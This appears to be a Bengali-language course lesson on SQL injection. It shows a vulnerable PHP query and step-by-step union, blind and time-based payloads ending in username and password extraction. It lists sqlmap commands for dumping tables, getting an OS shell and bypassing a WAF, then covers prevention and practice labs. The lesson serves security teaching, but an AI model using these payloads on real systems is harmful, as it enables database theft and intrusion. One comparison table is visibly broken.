# ক্লাস ১৮: SQL Injection — সম্পূর্ণ গাইড 💉

## 📌 এই ক্লাসে যা শিখবেন

- SQL Injection কী ও কিভাবে কাজ করে
- SQLi এর প্রকারভেদ (Union, Blind, Time-based, Error-based)
- ম্যানুয়াল SQLi exploitation
- SQLMap অটোমেশন
- প্রতিরোধ

---

## ১. SQL Injection কী?

ইউজার ইনপুটের মাধ্যমে SQL query তে ম্যালিশাস কোড ইনজেক্ট করা।

### Vulnerable Code (PHP)

```php
// ❌ দুর্বল কোড
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";

// ইনপুট: username = admin' --
// Query হয়ে যায়:
// SELECT * FROM users WHERE username='admin' --' AND password=''
// -- এর পরে সব কমেন্ট হয়ে যায়!
```

---

## ২. SQLi প্রকারভেদ ও Exploitation

### In-Band SQLi (Error-based)

```
# Error message থেকে তথ্য বের করা

' OR 1=1 --                                    → সব রো দেখা
' UNION SELECT 1,2,3 --                         → কলাম সংখ্যা জানা
' UNION SELECT null,version(),null --            → DB version
' UNION SELECT null,table_name,null FROM information_schema.tables --    → টেবিল নাম
' UNION SELECT null,column_name,null FROM information_schema.columns WHERE table_name='users' --  → কলাম নাম
' UNION SELECT null,username,password FROM users -- → ডেটা চুরি!
```

### Union-based SQLi ধাপে ধাপে

```
Step 1: কলাম সংখ্যা বের করুন
' ORDER BY 1 --    (কাজ করে)
' ORDER BY 2 --    (কাজ করে)
' ORDER BY 3 --    (কাজ করে)
' ORDER BY 4 --    (এরর!) → ৩টি কলাম আছে

Step 2: কোন কলাম ডিসপ্লে হয়?
' UNION SELECT 1,2,3 --
→ ২ নম্বর কলাম দেখায়

Step 3: ডেটাবেস ইনফো
' UNION SELECT 1,version(),3 --
' UNION SELECT 1,database(),3 --

Step 4: টেবিল নাম
' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database() --

Step 5: কলাম নাম
' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users' --

Step 6: ডেটা Extract
' UNION SELECT 1,GROUP_CONCAT(username,':',password),3 FROM users --
```

### Blind SQLi (Boolean-based)

```
# রেসপন্সে ডেটা দেখা যায় না, কিন্তু True/False বোঝা যায়

' AND 1=1 -- (True → স্বাভাবিক পেজ)
' AND 1=2 -- (False → ভিন্ন পেজ/এরর)

# ডেটাবেস নামের প্রথম অক্ষর?
' AND SUBSTRING(database(),1,1)='a' --  (False)
' AND SUBSTRING(database(),1,1)='d' --  (True!) → 'd'

# এভাবে একটি একটি ক্যারেক্টার বের করা হয়
```

### Time-based Blind SQLi

```
# কোনো ভিজ্যুয়াল পার্থক্য নেই, সময় দিয়ে বোঝা হয়

' AND IF(1=1, SLEEP(5), 0) --  → ৫ সেকেন্ড দেরি = True
' AND IF(1=2, SLEEP(5), 0) --  → সাথে সাথে = False

# ডেটাবেস নাম বের করা:
' AND IF(SUBSTRING(database(),1,1)='d', SLEEP(5), 0) --
```

---

## ৩. SQLMap — অটোমেটেড SQLi টুল

```bash
# বেসিক স্ক্যান
sqlmap -u "http://target.com/page?id=1"

# POST request
sqlmap -u "http://target.com/login" --data="username=admin&password=pass"

# ডেটাবেস লিস্ট
sqlmap -u "http://target.com/page?id=1" --dbs

# টেবিল লিস্ট
sqlmap -u "http://target.com/page?id=1" -D database_name --tables

# কলাম লিস্ট
sqlmap -u "http://target.com/page?id=1" -D database_name -T users --columns

# ডেটা ডাম্প
sqlmap -u "http://target.com/page?id=1" -D database_name -T users --dump

# OS Shell (যদি সম্ভব!)
sqlmap -u "http://target.com/page?id=1" --os-shell

# Cookie সহ
sqlmap -u "http://target.com/page?id=1" --cookie="session=abc123"

# Burp request file থেকে
sqlmap -r request.txt

# WAF bypass
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment,between
```

---

## ৪. ডেটাবেস ভিত্তিক পার্থক্য

| Feature | MySQL        | PostgreSQL    | MSSQL                   | Oracle                      |
| ------- | ------------ | ------------- | ----------------------- | --------------------------- | --- | --- | --- | --- |
| Comment | `-- ` বা `#` | `--`          | `--`                    | `--`                        |
| Version | `VERSION()`  | `version()`   | `@@VERSION`             | `v$version`                 |
| Concat  | `CONCAT()`   | `             |                         | `                           | `+` | `   |     | `   |
| String  | `'text'`     | `'text'`      | `'text'`                | `'text'`                    |
| Sleep   | `SLEEP(5)`   | `pg_sleep(5)` | `WAITFOR DELAY '0:0:5'` | `dbms_pipe.receive_message` |

---

## ৫. প্রতিরোধ

```python
# ✅ Parameterized Queries (Prepared Statements)
cursor.execute("SELECT * FROM users WHERE username = %s AND password = %s", (username, password))

# ✅ ORM ব্যবহার (SQLAlchemy, Django ORM)
user = User.objects.filter(username=username).first()

# ✅ Input Validation
# Whitelist approach — শুধু অনুমোদিত ক্যারেক্টার

# ✅ Least Privilege
# DB ইউজারকে শুধু প্রয়োজনীয় পারমিশন দিন

# ✅ WAF (Web Application Firewall)
# ModSecurity, Cloudflare WAF
```

---

## ৬. ল্যাব অনুশীলন

```
১. DVWA → SQL Injection (Low → Medium → High)
২. PortSwigger → SQL Injection labs (বিনামূল্যে!)
   https://portswigger.net/web-security/sql-injection
৩. SQLi-labs (GitHub)
```

---

## ✅ চেকলিস্ট

- [ ] SQLi কী ও কিভাবে কাজ করে বুঝি
- [ ] Union, Blind, Time-based SQLi পার্থক্য জানি
- [ ] ম্যানুয়াল SQLi exploitation করতে পারি
- [ ] SQLMap ব্যবহার করতে পারি
- [ ] প্রতিরোধ ব্যবস্থা জানি

---

[⬅️ আগের ক্লাস](class-17.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ১৯ — Cross-Site Scripting (XSS)](class-19.md)
